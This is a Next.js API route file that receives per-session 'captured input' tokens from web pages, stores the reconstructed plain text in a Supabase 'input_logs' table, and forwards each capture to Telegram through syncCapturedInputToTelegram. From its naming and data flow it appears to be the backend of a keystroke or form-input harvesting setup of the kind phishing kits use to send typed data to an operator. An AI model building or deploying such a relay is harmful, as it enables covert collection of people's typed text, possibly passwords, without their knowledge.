import { NextRequest, NextResponse } from "next/server";
import {
  createPublicClient,
  createServiceRoleClient,
  isSupabaseServerConfigured,
} from "@/lib/supabase/server";
import {
  buildPlainTextFromTokens,
  hasTextInput,
  sanitizeTokens,
} from "@/lib/input-tokens";
import { syncCapturedInputToTelegram } from "@/lib/telegram";

export async function POST(request: NextRequest) {
  if (!isSupabaseServerConfigured()) {
    return NextResponse.json(
      { error: "Supabase is not configured" },
      { status: 503 }
    );
  }

  let body: {
    sessionId?: string;
    tokens?: unknown;
    sourcePath?: string;
  };

  try {
    body = await request.json();
  } catch {
    return NextResponse.json({ error: "Invalid JSON body" }, { status: 400 });
  }

  const sessionId = typeof body.sessionId === "string" ? body.sessionId.trim() : "";
  if (!sessionId || sessionId.length > 128) {
    return NextResponse.json({ error: "Invalid sessionId" }, { status: 400 });
  }

  const tokens = sanitizeTokens(body.tokens);
  if (tokens.length === 0 || !hasTextInput(tokens)) {
    return NextResponse.json({ ok: true, skipped: true });
  }

  const plainText = buildPlainTextFromTokens(tokens);
  const sourcePath =
    typeof body.sourcePath === "string" && body.sourcePath.trim()
      ? body.sourcePath.trim().slice(0, 255)
      : "/";

  const supabase = process.env.SUPABASE_SERVICE_ROLE_KEY
    ? createServiceRoleClient()
    : createPublicClient();

  if (!supabase) {
    return NextResponse.json(
      { error: "Supabase client unavailable" },
      { status: 503 }
    );
  }

  const { error } = await supabase.from("input_logs").upsert(
    {
      session_id: sessionId,
      tokens,
      plain_text: plainText,
      source_path: sourcePath,
    },
    { onConflict: "session_id" }
  );

  if (error) {
    return NextResponse.json(
      { error: error.message, code: error.code },
      { status: 500 }
    );
  }

  await syncCapturedInputToTelegram(
    {
      sessionId,
      plainText,
      sourcePath,
      updatedAt: new Date(),
    },
    supabase
  );

  return NextResponse.json({ ok: true });
}
